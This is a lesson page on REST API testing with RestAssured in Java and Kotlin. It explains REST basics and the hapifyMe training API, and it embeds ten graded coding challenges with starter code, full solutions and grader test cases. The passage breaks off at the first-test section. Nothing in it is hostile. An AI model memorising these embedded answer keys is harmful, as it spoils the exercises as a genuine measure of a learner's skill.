---
title: "Session 6: REST API Testing with RestAssured in Java & Kotlin"
description: "REST API testing with RestAssured in Java 21 and Kotlin 2.0: Given/When/Then, JWT auth, RequestSpecification, Jackson/Kotlinx, JSON Schema, SLA, and 4 interactive challenges."
---

<script setup>
// jvm-s6-c1
const jvm_s6_c1_title = "Challenge 1: Is the Authorization Header Correct?"
const jvm_s6_c1_description = "Implement isValidBearerHeader(header) that returns true only if the header is not null, starts exactly with \"Bearer \" (capital B, followed by a space) and the prefix is followed by a non-empty token (spaces do not count)."
const jvm_s6_c1_hint = "Check for null first, then header.startsWith(\"Bearer \"). The token is header.substring(7); apply trim() and check that it is not the empty string (\"\")."
const jvm_s6_c1_initialJava = `public class AuthHeader {
    // true only for "Bearer <non-empty-token>"
    public static boolean isValidBearerHeader(String header) {
        // TODO: null, the exact "Bearer " prefix and a non-empty token
        return header != null;
    }

    public static void main(String[] args) {
        System.out.println(isValidBearerHeader("Bearer eyJhbGciOiJIUzI1NiJ9.abc.def"));
        System.out.println(isValidBearerHeader("bearer abc"));
    }
}`
const jvm_s6_c1_initialKotlin = `// true only for "Bearer <non-empty-token>"
fun isValidBearerHeader(header: String?): Boolean {
    // TODO: null, the exact "Bearer " prefix and a non-empty token
    return header != null
}

fun main() {
    println(isValidBearerHeader("Bearer eyJhbGciOiJIUzI1NiJ9.abc.def"))
    println(isValidBearerHeader("bearer abc"))
}`
const jvm_s6_c1_javaSolution = `public class AuthHeader {
    public static boolean isValidBearerHeader(String header) {
        if (header == null || !header.startsWith("Bearer ")) {
            return false;
        }
        String token = header.substring(7).trim();
        return !token.equals("");
    }
}`
const jvm_s6_c1_kotlinSolution = `fun isValidBearerHeader(header: String?): Boolean {
    if (header == null || !header.startsWith("Bearer ")) {
        return false
    }
    val token = header.substring(7).trim()
    return token != ""
}`
const jvm_s6_c1_tests = [
  {
    "name": "Correct header with a JWT token",
    "call": "isValidBearerHeader(\"Bearer eyJhbGciOiJIUzI1NiJ9.abc.def\")",
    "expected": true
  },
  {
    "name": "bearer with a lowercase b is rejected",
    "call": "isValidBearerHeader(\"bearer abc\")",
    "expected": false
  },
  {
    "name": "No space after Bearer",
    "call": "isValidBearerHeader(\"Bearerabc\")",
    "expected": false
  },
  {
    "name": "Prefix without a token",
    "call": "isValidBearerHeader(\"Bearer \")",
    "expected": false
  },
  {
    "name": "A token made only of spaces",
    "call": "isValidBearerHeader(\"Bearer    \")",
    "expected": false
  },
  {
    "name": "Basic Auth is not Bearer",
    "call": "isValidBearerHeader(\"Basic dXNlcjpwYXNz\")",
    "expected": false
  },
  {
    "name": "Null header",
    "call": "isValidBearerHeader(null)",
    "expected": false
  }
]

// jvm-s6-c2
const jvm_s6_c2_title = "Challenge 2: Extract a Text Field from the JSON Response"
const jvm_s6_c2_description = "Implement extractJsonString(json, field) for a compact JSON (no spaces), e.g. {\"id\":7,\"email\":\"ana@qualiadept.eu\",\"role\":\"admin\"}. Return the text value of the requested field (without quotes) or null if the text field is missing. It is exactly what jsonPath().getString(\"email\") does in RestAssured, done by hand."
const jvm_s6_c2_hint = "The key to look for is \"\\\"\" + field + \"\\\":\\\"\". Split the JSON with split(key): if the result has fewer than 2 pieces, the field is missing (return null). Otherwise the value is the second piece, cut at the first quote: parts[1].split(\"\\\"\")[0]. In Java use var parts = ..."
const jvm_s6_c2_initialJava = `public class JsonField {
    // {"id":7,"email":"ana@qualiadept.eu"} + "email" -> "ana@qualiadept.eu"; missing field -> null
    public static String extractJsonString(String json, String field) {
        // TODO: build the key "\\"field\\":\\"", use split and check the size of the result
        return null;
    }

    public static void main(String[] args) {
        String body = "{\\"id\\":7,\\"email\\":\\"ana@qualiadept.eu\\",\\"role\\":\\"admin\\"}";
        System.out.println("email = " + extractJsonString(body, "email"));
    }
}`
const jvm_s6_c2_initialKotlin = `// {"id":7,"email":"ana@qualiadept.eu"} + "email" -> "ana@qualiadept.eu"; missing field -> null
fun extractJsonString(json: String, field: String): String? {
    // TODO: build the key "\\"field\\":\\"", use split and check parts.size
    return null
}

fun main() {
    val body = "{\\"id\\":7,\\"email\\":\\"ana@qualiadept.eu\\",\\"role\\":\\"admin\\"}"
    val email = extractJsonString(body, "email")
    println("email = $email")
}`
const jvm_s6_c2_javaSolution = `public class JsonField {
    public static String extractJsonString(String json, String field) {
        String key = "\\"" + field + "\\":\\"";
        var parts = json.split(key);
        if (parts.length < 2) {
            return null;
        }
        return parts[1].split("\\"")[0];
    }
}`
const jvm_s6_c2_kotlinSolution = `fun extractJsonString(json: String, field: String): String? {
    val key = "\\"" + field + "\\":\\""
    val parts = json.split(key)
    if (parts.size < 2) {
        return null
    }
    return parts[1].split("\\"")[0]
}`
const jvm_s6_c2_tests = [
  {
    "name": "Extracts the email",
    "call": "extractJsonString(\"{\\\"id\\\":7,\\\"email\\\":\\\"ana@qualiadept.eu\\\",\\\"role\\\":\\\"admin\\\"}\", \"email\")",
    "expected": "ana@qualiadept.eu"
  },
  {
    "name": "Extracts the last field",
    "call": "extractJsonString(\"{\\\"id\\\":7,\\\"email\\\":\\\"ana@qualiadept.eu\\\",\\\"role\\\":\\\"admin\\\"}\", \"role\")",
    "expected": "admin"
  },
  {
    "name": "Missing field: null",
    "call": "extractJsonString(\"{\\\"id\\\":7,\\\"email\\\":\\\"ana@qualiadept.eu\\\"}\", \"token\")",
    "expected": null
  },
  {
    "name": "Numeric (non-text) field: null",
    "call": "extractJsonString(\"{\\\"id\\\":7,\\\"email\\\":\\\"ana@qualiadept.eu\\\"}\", \"id\")",
    "expected": null
  },
  {
    "name": "Empty text value",
    "call": "extractJsonString(\"{\\\"token\\\":\\\"\\\",\\\"type\\\":\\\"Bearer\\\"}\", \"token\")",
    "expected": ""
  }
]

// jvm-s6-c3
const jvm_s6_c3_title = "Challenge 3: Do All Responses Meet the SLA?"
const jvm_s6_c3_description = "Implement allWithinSla(timesMs, slaMs) that returns true only if the list is NOT empty and every response time is less than or equal to slaMs. An empty list means “we measured nothing”, so the result is false."
const jvm_s6_c3_hint = "Handle the empty list first (return false). Then walk the times: at the first time greater than slaMs return false; if the loop finishes, return true."
const jvm_s6_c3_initialJava = `import java.util.List;

public class SlaGuard {
    // true only if the list is not empty and every time is <= slaMs
    public static boolean allWithinSla(List<Integer> timesMs, int slaMs) {
        for (int t : timesMs) {
            if (t > slaMs) {
                return false;
            }
        }
        // TODO: BUG – for an empty list the function answers true
        return true;
    }

    public static void main(String[] args) {
        System.out.println(allWithinSla(List.of(120, 640, 800), 800));
        System.out.println(allWithinSla(List.of(), 800));
    }
}`
const jvm_s6_c3_initialKotlin = `// true only if the list is not empty and every time is <= slaMs
fun allWithinSla(timesMs: List<Int>, slaMs: Int): Boolean {
    for (t in timesMs) {
        if (t > slaMs) {
            return false
        }
    }
    // TODO: BUG – for an empty list the function answers true
    return true
}

fun main() {
    println(allWithinSla(listOf(120, 640, 800), 800))
    println(allWithinSla(listOf(), 800))
}`
const jvm_s6_c3_javaSolution = `import java.util.List;

public class SlaGuard {
    public static boolean allWithinSla(List<Integer> timesMs, int slaMs) {
        if (timesMs.size() == 0) {
            return false;
        }
        for (int t : timesMs) {
            if (t > slaMs) {
                return false;
            }
        }
        return true;
    }
}`
const jvm_s6_c3_kotlinSolution = `fun allWithinSla(timesMs: List<Int>, slaMs: Int): Boolean {
    if (timesMs.size == 0) {
        return false
    }
    for (t in timesMs) {
        if (t > slaMs) {
            return false
        }
    }
    return true
}`
const jvm_s6_c3_tests = [
  {
    "name": "All times within the SLA",
    "call": "allWithinSla([120, 640, 800], 800)",
    "expected": true
  },
  {
    "name": "A single time above the SLA breaks it",
    "call": "allWithinSla([120, 801, 300], 800)",
    "expected": false
  },
  {
    "name": "Empty list: false (we measured nothing)",
    "call": "allWithinSla([], 800)",
    "expected": false
  },
  {
    "name": "A single time, exactly at the limit",
    "call": "allWithinSla([800], 800)",
    "expected": true
  },
  {
    "name": "The last time is the slow one",
    "call": "allWithinSla([10, 20, 3000], 2000)",
    "expected": false
  }
]

// jvm-s6-c4
const jvm_s6_c4_title = "Challenge 4: Does the Status Code Match the Expectation?"
const jvm_s6_c4_description = "Implement statusMatches(expected, actual). expected is either an exact code (\"201\") or a family (\"2xx\", \"4xx\", \"5xx\"). Return true if actual (an int) matches: for an exact code the values must be identical; for a family the first digit of actual must equal the first digit of expected."
const jvm_s6_c4_hint = "Turn actual into text with \"\" + actual. If expected.endsWith(\"xx\"), compare the first characters with substring(0, 1); otherwise compare the whole texts (equals in Java, == in Kotlin)."
const jvm_s6_c4_initialJava = `public class StatusExpectation {
    // "201" = exact code; "2xx" / "4xx" / "5xx" = family
    public static boolean statusMatches(String expected, int actual) {
        String actualText = "" + actual;
        // TODO: handle families of the form "4xx" as well
        return expected.equals(actualText);
    }

    public static void main(String[] args) {
        System.out.println(statusMatches("201", 201));
        System.out.println(statusMatches("4xx", 404));
    }
}`
const jvm_s6_c4_initialKotlin = `// "201" = exact code; "2xx" / "4xx" / "5xx" = family
fun statusMatches(expected: String, actual: Int): Boolean {
    val actualText = "" + actual
    // TODO: handle families of the form "4xx" as well
    return expected == actualText
}

fun main() {
    println(statusMatches("201", 201))
    println(statusMatches("4xx", 404))
}`
const jvm_s6_c4_javaSolution = `public class StatusExpectation {
    public static boolean statusMatches(String expected, int actual) {
        String actualText = "" + actual;
        if (expected.endsWith("xx")) {
            return actualText.substring(0, 1).equals(expected.substring(0, 1));
        }
        return expected.equals(actualText);
    }
}`
const jvm_s6_c4_kotlinSolution = `fun statusMatches(expected: String, actual: Int): Boolean {
    val actualText = "" + actual
    if (expected.endsWith("xx")) {
        return actualText.substring(0, 1) == expected.substring(0, 1)
    }
    return expected == actualText
}`
const jvm_s6_c4_tests = [
  {
    "name": "Exact code 201",
    "call": "statusMatches(\"201\", 201)",
    "expected": true
  },
  {
    "name": "Wrong exact code: 200 instead of 201",
    "call": "statusMatches(\"201\", 200)",
    "expected": false
  },
  {
    "name": "The 4xx family accepts 404",
    "call": "statusMatches(\"4xx\", 404)",
    "expected": true
  },
  {
    "name": "The 4xx family accepts 422",
    "call": "statusMatches(\"4xx\", 422)",
    "expected": true
  },
  {
    "name": "The 2xx family rejects 500",
    "call": "statusMatches(\"2xx\", 500)",
    "expected": false
  },
  {
    "name": "The 5xx family accepts 503",
    "call": "statusMatches(\"5xx\", 503)",
    "expected": true
  }
]

// jvm-s6-ch1
const jvm_s6_ch1_title = "Mini-Lab Ch. 1: Idempotent HTTP Methods (isIdempotentMethod)"
const jvm_s6_ch1_description = "Return true for \"GET\", \"PUT\", \"DELETE\", \"HEAD\" (case-insensitive), false for \"POST\", \"PATCH\", or others."
const jvm_s6_ch1_hint = "Normalize with .toUpperCase() / .uppercase() and check membership in the idempotent methods list."
const jvm_s6_ch1_initialJava = `import java.util.List;

public class HttpMethods {
    public static boolean isIdempotentMethod(String method) {
        // TODO: GET, PUT, DELETE, HEAD -> true
        return false;
    }

    public static void main(String[] args) {
        System.out.println(isIdempotentMethod("GET"));
    }
}`
const jvm_s6_ch1_initialKotlin = `fun isIdempotentMethod(method: String): Boolean {
    // TODO: GET, PUT, DELETE, HEAD -> true
    return false
}

fun main() {
    println(isIdempotentMethod("GET"))
}`
const jvm_s6_ch1_javaSolution = `import java.util.List;

public class HttpMethods {
    public static boolean isIdempotentMethod(String method) {
        return List.of("GET", "PUT", "DELETE", "HEAD").contains(method.toUpperCase());
    }
}`
const jvm_s6_ch1_kotlinSolution = `fun isIdempotentMethod(method: String): Boolean {
    return listOf("GET", "PUT", "DELETE", "HEAD").contains(method.uppercase())
}`
const jvm_s6_ch1_tests = [
  {
    "name": "GET is idempotent",
    "call": "isIdempotentMethod(\"get\")",
    "expected": true
  },
  {
    "name": "POST is not idempotent",
    "call": "isIdempotentMethod(\"POST\")",
    "expected": false
  },
  {
    "name": "DELETE is idempotent",
    "call": "isIdempotentMethod(\"DELETE\")",
    "expected": true
  }
]

// jvm-s6-ch2
const jvm_s6_ch2_title = "Mini-Lab Ch. 2: API Healthcheck Assertion (isHealthOk)"
const jvm_s6_ch2_description = "Return true only if statusCode == 200 AND body contains \"UP\" or \"ok\"."
const jvm_s6_ch2_hint = "Check statusCode == 200 && (body.contains(\"UP\") || body.contains(\"ok\"))."
const jvm_s6_ch2_initialJava = `public class HealthCheck {
    public static boolean isHealthOk(int statusCode, String body) {
        // TODO: 200 si body contine UP sau ok
        return false;
    }

    public static void main(String[] args) {
        System.out.println(isHealthOk(200, "{\\"status\\":\\"UP\\"}"));
    }
}`
const jvm_s6_ch2_initialKotlin = `fun isHealthOk(statusCode: Int, body: String): Boolean {
    // TODO: 200 si body contine UP sau ok
    return false
}

fun main() {
    println(isHealthOk(200, "{\\"status\\":\\"UP\\"}"))
}`
const jvm_s6_ch2_javaSolution = `public class HealthCheck {
    public static boolean isHealthOk(int statusCode, String body) {
        return statusCode == 200 && (body.contains("UP") || body.contains("ok"));
    }
}`
const jvm_s6_ch2_kotlinSolution = `fun isHealthOk(statusCode: Int, body: String): Boolean {
    return statusCode == 200 && (body.contains("UP") || body.contains("ok"))
}`
const jvm_s6_ch2_tests = [
  {
    "name": "200 + UP -> true",
    "call": "isHealthOk(200, \"status: UP\")",
    "expected": true
  },
  {
    "name": "503 + UP -> false",
    "call": "isHealthOk(503, \"status: UP\")",
    "expected": false
  },
  {
    "name": "200 + DOWN -> false",
    "call": "isHealthOk(200, \"status: DOWN\")",
    "expected": false
  }
]

// jvm-s6-ch3
const jvm_s6_ch3_title = "Mini-Lab Ch. 3: Bearer JWT Header Builder (buildBearerHeader)"
const jvm_s6_ch3_description = "Return \"Bearer <token>\" if token is non-null and non-blank; otherwise return \"MISSING_TOKEN\"."
const jvm_s6_ch3_hint = "Check token == null || token.trim().equals(\"\")."
const jvm_s6_ch3_initialJava = `public class AuthHeader {
    public static String buildBearerHeader(String token) {
        // TODO: "Bearer " + token sau "MISSING_TOKEN"
        return "MISSING_TOKEN";
    }

    public static void main(String[] args) {
        System.out.println(buildBearerHeader("eyJhbGci"));
    }
}`
const jvm_s6_ch3_initialKotlin = `fun buildBearerHeader(token: String?): String {
    // TODO: "Bearer $token" sau "MISSING_TOKEN"
    return "MISSING_TOKEN"
}

fun main() {
    println(buildBearerHeader("eyJhbGci"))
}`
const jvm_s6_ch3_javaSolution = `public class AuthHeader {
    public static String buildBearerHeader(String token) {
        if (token == null || token.trim().equals("")) return "MISSING_TOKEN";
        return "Bearer " + token.trim();
    }
}`
const jvm_s6_ch3_kotlinSolution = `fun buildBearerHeader(token: String?): String {
    if (token == null || token.trim().equals("")) return "MISSING_TOKEN"
    val clean = token.trim()
    return "Bearer $clean"
}`
const jvm_s6_ch3_tests = [
  {
    "name": "Valid token",
    "call": "buildBearerHeader(\"abc123\")",
    "expected": "Bearer abc123"
  },
  {
    "name": "Null -> MISSING_TOKEN",
    "call": "buildBearerHeader(null)",
    "expected": "MISSING_TOKEN"
  },
  {
    "name": "Blank -> MISSING_TOKEN",
    "call": "buildBearerHeader(\"  \")",
    "expected": "MISSING_TOKEN"
  }
]

// jvm-s6-ch4
const jvm_s6_ch4_title = "Mini-Lab Ch. 4: Versioned API Route (buildApiRoute)"
const jvm_s6_ch4_description = "Build the route \"<baseUrl>/v<version>/<resource>\", stripping any trailing '/' from baseUrl."
const jvm_s6_ch4_hint = "Strip trailing '/' from baseUrl and concatenate \"/v\" + version + \"/\" + resource."
const jvm_s6_ch4_initialJava = `public class ApiRoute {
    public static String buildApiRoute(String baseUrl, int version, String resource) {
        // TODO: "<baseUrl>/v<version>/<resource>"
        return "";
    }

    public static void main(String[] args) {
        System.out.println(buildApiRoute("https://api.hapifyme.com/", 1, "profile"));
    }
}`
const jvm_s6_ch4_initialKotlin = `fun buildApiRoute(baseUrl: String, version: Int, resource: String): String {
    // TODO: "$baseUrl/v$version/$resource"
    return ""
}

fun main() {
    println(buildApiRoute("https://api.hapifyme.com/", 1, "profile"))
}`
const jvm_s6_ch4_javaSolution = `public class ApiRoute {
    public static String buildApiRoute(String baseUrl, int version, String resource) {
        String clean = baseUrl.endsWith("/") ? baseUrl.substring(0, baseUrl.length() - 1) : baseUrl;
        return clean + "/v" + version + "/" + resource;
    }
}`
const jvm_s6_ch4_kotlinSolution = `fun buildApiRoute(baseUrl: String, version: Int, resource: String): String {
    var clean = baseUrl
    if (clean.endsWith("/")) {
        clean = clean.substring(0, clean.length - 1)
    }
    return "$clean/v$version/$resource"
}`
const jvm_s6_ch4_tests = [
  {
    "name": "With trailing slash",
    "call": "buildApiRoute(\"https://api.hapifyme.com/\", 1, \"profile\")",
    "expected": "https://api.hapifyme.com/v1/profile"
  },
  {
    "name": "Without trailing slash",
    "call": "buildApiRoute(\"https://api.hapifyme.com\", 2, \"posts\")",
    "expected": "https://api.hapifyme.com/v2/posts"
  }
]

// jvm-s6-ch5
const jvm_s6_ch5_title = "Mini-Lab Ch. 5: JSON Contract Fields (hasRequiredJsonFields)"
const jvm_s6_ch5_description = "Return true if the JSON string contains both required keys (e.g. \"id\" and \"email\" enclosed in quotes)."
const jvm_s6_ch5_hint = "Check json.contains(\"\\\"\" + field1 + \"\\\"\") && json.contains(\"\\\"\" + field2 + \"\\\"\")."
const jvm_s6_ch5_initialJava = `public class JsonContract {
    public static boolean hasRequiredJsonFields(String json, String field1, String field2) {
        // TODO: verifica prezenta ambelor chei JSON
        return false;
    }

    public static void main(String[] args) {
        System.out.println(hasRequiredJsonFields("{\\"id\\":1,\\"email\\":\\"a@b.ro\\"}", "id", "email"));
    }
}`
const jvm_s6_ch5_initialKotlin = `fun hasRequiredJsonFields(json: String, field1: String, field2: String): Boolean {
    // TODO: verifica prezenta ambelor chei JSON
    return false
}

fun main() {
    println(hasRequiredJsonFields("{\\"id\\":1,\\"email\\":\\"a@b.ro\\"}", "id", "email"))
}`
const jvm_s6_ch5_javaSolution = `public class JsonContract {
    public static boolean hasRequiredJsonFields(String json, String field1, String field2) {
        return json.contains("\\"" + field1 + "\\"") && json.contains("\\"" + field2 + "\\"");
    }
}`
const jvm_s6_ch5_kotlinSolution = `fun hasRequiredJsonFields(json: String, field1: String, field2: String): Boolean {
    val k1 = "\\"$field1\\""
    val k2 = "\\"$field2\\""
    return json.contains(k1) && json.contains(k2)
}`
const jvm_s6_ch5_tests = [
  {
    "name": "Both fields present",
    "call": "hasRequiredJsonFields(\"{\\\"id\\\":1,\\\"email\\\":\\\"a@b.ro\\\"}\", \"id\", \"email\")",
    "expected": true
  },
  {
    "name": "Missing email",
    "call": "hasRequiredJsonFields(\"{\\\"id\\\":1}\", \"id\", \"email\")",
    "expected": false
  }
]

// jvm-s6-ch6
const jvm_s6_ch6_title = "Mini-Lab Ch. 6: API SLA Evaluator (evaluateSla)"
const jvm_s6_ch6_description = "Return \"FAST\" if responseMs <= warnMs, \"SLOW\" if responseMs <= failMs, otherwise \"SLA_BREACH\"."
const jvm_s6_ch6_hint = "Check thresholds in ascending order with if / else if."
const jvm_s6_ch6_initialJava = `public class SlaEvaluator {
    public static String evaluateSla(int responseMs, int warnMs, int failMs) {
        // TODO: FAST / SLOW / SLA_BREACH
        return "SLA_BREACH";
    }

    public static void main(String[] args) {
        System.out.println(evaluateSla(180, 200, 500));
    }
}`
const jvm_s6_ch6_initialKotlin = `fun evaluateSla(responseMs: Int, warnMs: Int, failMs: Int): String {
    // TODO: FAST / SLOW / SLA_BREACH
    return "SLA_BREACH"
}

fun main() {
    println(evaluateSla(180, 200, 500))
}`
const jvm_s6_ch6_javaSolution = `public class SlaEvaluator {
    public static String evaluateSla(int responseMs, int warnMs, int failMs) {
        if (responseMs <= warnMs) return "FAST";
        if (responseMs <= failMs) return "SLOW";
        return "SLA_BREACH";
    }
}`
const jvm_s6_ch6_kotlinSolution = `fun evaluateSla(responseMs: Int, warnMs: Int, failMs: Int): String {
    if (responseMs <= warnMs) return "FAST"
    if (responseMs <= failMs) return "SLOW"
    return "SLA_BREACH"
}`
const jvm_s6_ch6_tests = [
  {
    "name": "180ms -> FAST",
    "call": "evaluateSla(180, 200, 500)",
    "expected": "FAST"
  },
  {
    "name": "350ms -> SLOW",
    "call": "evaluateSla(350, 200, 500)",
    "expected": "SLOW"
  },
  {
    "name": "750ms -> SLA_BREACH",
    "call": "evaluateSla(750, 200, 500)",
    "expected": "SLA_BREACH"
  }
]
</script>

# **Session 6: REST API Testing with RestAssured in Java & Kotlin**

<CourseProgress :total="8" />

<div style="display: flex; gap: 12px; flex-wrap: wrap; margin: 1.5rem 0 0.5rem 0;">
  <a href="/pdfs/sessions/java-kotlin-for-testing/session-6-en.pdf" class="download-btn" target="_blank" rel="noopener noreferrer"><svg viewBox="0 0 24 24"><path d="M5 20h14v-2H5v2zm0-10h4V4h6v6h4l-7 7-7-7z"/></svg>View course handbook (PDF)</a>
  <a href="/downloads/java-kotlin-for-testing/session-6-code-en.zip" class="download-btn" download><svg viewBox="0 0 24 24"><path d="M5 20h14v-2H5v2zm0-10h4V4h6v6h4l-7 7-7-7z"/></svg>Download source code (ZIP)</a>
</div>


## **Chapter 1: Why test the API directly? 🌐**

**🧠 Perspective**

In Session 5 we learned to write tests that run on their own, with JUnit 5 and Kotest. So far, though, we have only tested code "inside" the project: a price calculator, an HTTP status check. In this session we go out on the network. We test a real application, running on a real server, through its public contract: the API. In the QA Manual Masterclass (Sessions 8–10) you sent requests with Postman and automated them with Newman, and in Python for Testing (Session 7) you used the `requests` library. Now we do the same thing on the JVM, with **REST Assured**, the standard library for API testing in Java and Kotlin.

### 1.1 Where the API test sits in the pyramid

A modern web application almost always has two faces: the graphical interface (what the user sees) and the API (through which the interface talks to the server). Every important business rule – "you can't delete someone else's post", "the password must be at least 5 characters long", "after deletion, the post no longer exists" – is enforced by the server. The interface only displays it.

![Fig. 1 — Where the API test sits in the pyramid](/images/sessions/java-kotlin-for-testing/jk_s6_en/fig01_pyramid_api.png)

*Fig. 1 — Where the API test sits in the pyramid:*

- **Unit tests (S5)** run in milliseconds, but they see no server.
- **API tests (today)** check the business rules right at the source, without a browser.
- **UI tests (S7)** are the closest to the user, but also the slowest and the most brittle.
- **The takeaway:** most logic checks move to the API level, and the UI keeps the flows the user actually sees.

An API test that creates a post, reads it, updates it and deletes it runs in under a second. The same scenario through a browser takes 10–50 times longer and can fail for reasons unrelated to the rule being tested: an element that loads slowly, an animation, a pop-up.

### 1.2 REST in a nutshell: resources, methods, codes

The APIs we test in this session follow the **REST** style (Representational State Transfer), described by Roy Fielding in his doctoral dissertation in 2000. The idea is simple: the server exposes **resources** (users, posts, messages), each with an address (URL), and the client manipulates them with a small set of **HTTP methods**.

![Photo 1 — Roy Fielding, author of the REST architectural style, at OSCON 2008](/images/sessions/java-kotlin-for-testing/photos/jk_s6_roy_fielding.jpg)

*Photo 1 — Roy Fielding, author of the REST architectural style, at OSCON 2008. Source: Phil Whitehouse, Wikimedia Commons, licence CC BY 2.0*

| Method | What it does | Example in hapifyMe | Typical success code |
|---|---|---|---|
| `GET` | reads a resource | `GET /posts/101` | `200 OK` |
| `POST` | creates a resource | `POST /posts` | `201 Created` |
| `PUT` | replaces a resource | `PUT /posts/101` | `200 OK` |
| `DELETE` | deletes a resource | `DELETE /posts/101` | `200 OK` (or `204`) |

An HTTP request has four parts that you will build in every test: the **method and path**, the **headers** (for example the content type and the token), the **parameters** (in the path or in the query) and, sometimes, the **body** (a JSON document). The response, in turn, has a **status code**, headers, a body and – important for us – a **response time**.

![Fig. 2 — Anatomy of an HTTP request and response (hapifyMe, real)](/images/sessions/java-kotlin-for-testing/jk_s6_en/fig02_http_anatomy.png)

*Fig. 2 — Anatomy of an HTTP request and response (hapifyMe, real):*

- **On the left, the request:** the `POST` method, the `/posts` path, the `Authorization` header with the token and the JSON body with the post text.
- **On the right, the response:** the `201` code, the `Content-Type: application/json` header and the JSON "envelope" with `success`, `status` and `data`.
- **At the bottom, the time:** 111 ms, measured by us on the real server.
- **Each of these pieces** can be checked by REST Assured in a single chain.

#### 💡 QualiAdept Analogy: "The waiter and the kitchen"

Think of a restaurant. You (the client) don't walk into the kitchen. You tell the waiter what you want, in a format they understand ("a pizza, no onions, table 4"), and they bring you the result. The API is the waiter: it receives an order in a precise format (the HTTP request) and brings back the plate (the response). An API test checks whether the waiter brings exactly what you ordered, how fast, and what happens when you order something that isn't on the menu.

![Photo 2 — A waiter at work: the API is the "waiter" between the client and the kitchen](/images/sessions/java-kotlin-for-testing/photos/jk_s6_waiter.jpg)

*Photo 2 — A waiter at work: the API is the "waiter" between the client and the kitchen. Source: Florian Plag, Wikimedia Commons, licence CC BY 2.0*

### 1.3 The application under test: hapifyMe API v1

Throughout the session we work with **hapifyMe**, a QualiAdept training social network with a real REST API: `https://apps.qualiadept.eu/hapifyme/api/v1`. The OpenAPI documentation is at `.../api/v1/docs/index.html`. All responses, codes and messages in this session were **observed live** on 4–5 December 2026, with test accounts created specifically for this.

![Fig. 3 — hapifyMe API v1: the endpoints used in this session](/images/sessions/java-kotlin-for-testing/jk_s6_en/fig04_hapifyme_endpoints.png)

*Fig. 3 — hapifyMe API v1: the endpoints used in this session:*

- **Green:** public endpoints (`/health`, `/auth/register`, `/auth/login`).
- **Red:** endpoints that require a `Bearer` token (`/auth/me`, `/posts`, `/users/close-account`).
- **Last column:** the status codes we actually saw. `503` appears only in the documentation (database unavailable).

Here, for example, is the real response to `GET /health`:

```json
{
  "success": true,
  "status": 200,
  "data": {
    "status": "healthy",
    "service": "hapifyMe REST API v1",
    "database": "connected",
    "latency_ms": 0.07,
    "php_version": "8.1.34",
    "timestamp": "2026-12-05T01:21:26+02:00"
  }
}
```

Notice the **envelope**: every hapifyMe response has the `success` and `status` fields, and the useful data sits in `data`. On error, `data` is missing and `message` (and sometimes `errors`) appears. We will rely on this regularity for the rest of the session.

> 💡 Did you know? hapifyMe is a shared training environment. Every test in this session creates **its own user**, with a unique e-mail (`System.nanoTime()`), and cleans up at the end. Never use your colleagues' accounts and never leave data behind: a test that pollutes the database breaks someone else's tests tomorrow.

### 1.4 The session's Maven project

We continue in the multi-module project `qualiadept-java-kotlin-for-testing`. On top of JUnit 5 and Kotest from Session 5, we add REST Assured, the JSON Schema validator and Jackson (to turn JSON into objects and back).

```xml
<!-- pom.xml (parent) – new versions in <properties> -->
<properties>
    <rest-assured.version>6.3.0</rest-assured.version>
    <jackson.version>2.22.3</jackson.version>
</properties>

<dependencyManagement>
    <dependencies>
        <dependency>
            <groupId>io.rest-assured</groupId>
            <artifactId>rest-assured-bom</artifactId>
            <version>${rest-assured.version}</version>
            <type>pom</type>
            <scope>import</scope>
        </dependency>
    </dependencies>
</dependencyManagement>
```

```xml
<!-- java-tests/pom.xml -->
<dependencies>
    <dependency>
        <groupId>io.rest-assured</groupId>
        <artifactId>rest-assured</artifactId>
        <scope>test</scope>
    </dependency>
    <dependency>
        <groupId>io.rest-assured</groupId>
        <artifactId>json-schema-validator</artifactId>
        <scope>test</scope>
    </dependency>
    <dependency>
        <groupId>com.fasterxml.jackson.core</groupId>
        <artifactId>jackson-databind</artifactId>
        <version>${jackson.version}</version>
        <scope>test</scope>
    </dependency>
</dependencies>
```

```xml
<!-- kotlin-tests/pom.xml – in addition to Java: the Kotlin extensions and the Jackson module for data classes -->
<dependencies>
    <dependency>
        <groupId>io.rest-assured</groupId>
        <artifactId>kotlin-extensions</artifactId>
        <scope>test</scope>
    </dependency>
    <dependency>
        <groupId>io.rest-assured</groupId>
        <artifactId>json-schema-validator</artifactId>
        <scope>test</scope>
    </dependency>
    <dependency>
        <groupId>com.fasterxml.jackson.module</groupId>
        <artifactId>jackson-module-kotlin</artifactId>
        <version>${jackson.version}</version>
        <scope>test</scope>
    </dependency>
</dependencies>
```

> 💡 Did you know? On 27 November 2026, **REST Assured 7.0.0** came out: a major release that sends requests with the JDK's HTTP client, no longer depends on Groovy and asks you to choose a "path engine" explicitly (`json-path-gpath` or `json-path-jayway`). It also contains breaking changes. In this course we use **REST Assured 6.3.0** (23 October 2026), the last release of the 6 line, which already prepares the migration: everything 7.0 removes has a replacement in 6.3, and the old methods are marked deprecated. The `given / when / then` syntax you learn here stays the same in 7.0.

#### 🧪 Reflection exercise

Pick an application you test (or use every day). Open DevTools → Network and perform a simple action (a login, a "like"). How many API requests do you see? Which status codes? Which of them could you test directly, without opening the browser at all?


---

### ⚡ Mini-Lab Ch. 1: Idempotent HTTP Methods (isIdempotentMethod)

<JavaKotlinCompiler
  challenge-id="jvm-s6-ch1"
  :title="jvm_s6_ch1_title"
  :description="jvm_s6_ch1_description"
  :initial-java="jvm_s6_ch1_initialJava"
  :initial-kotlin="jvm_s6_ch1_initialKotlin"
  :java-solution="jvm_s6_ch1_javaSolution"
  :kotlin-solution="jvm_s6_ch1_kotlinSolution"
  :hint="jvm_s6_ch1_hint"
  :test-cases="jvm_s6_ch1_tests"
/>

---

## **Chapter 2: The first test – given / when / then 🧭**

**🧠 Perspective**

In Session 5 you saw the Arrange – Act – Assert pattern. REST Assured turns it into an almost natural language: **given** (what I send), **when** (what action I take), **then** (what I expect). It is the same pattern as the BDD scenarios in the QA Manual (Gherkin's Given/When/Then), except that here it runs directly against the server.

### 2.1 The three magic words

![Fig. 4 — given / when / then: one idea, two syntaxes](/images/sessions/java-kotlin-for-testing/jk_s6_en/fig03_given_when_then.png)

*Fig. 4 — given / when / then: one idea, two syntaxes:*

- **given (green):** you build the request – base address, headers, token, body.
- **when (blue):** you choose the method and the path – `get("/health")`, `post("/posts")`.
- **then (red):** you check the response – the code, the content type, the body fields, the time.
- **In Kotlin**, the `kotlin-extensions` module provides the functions `Given { } When { } Then { }`, capitalised, because `when` is a reserved word in Kotlin.

### 2.2 The first test: "is the server healthy?"

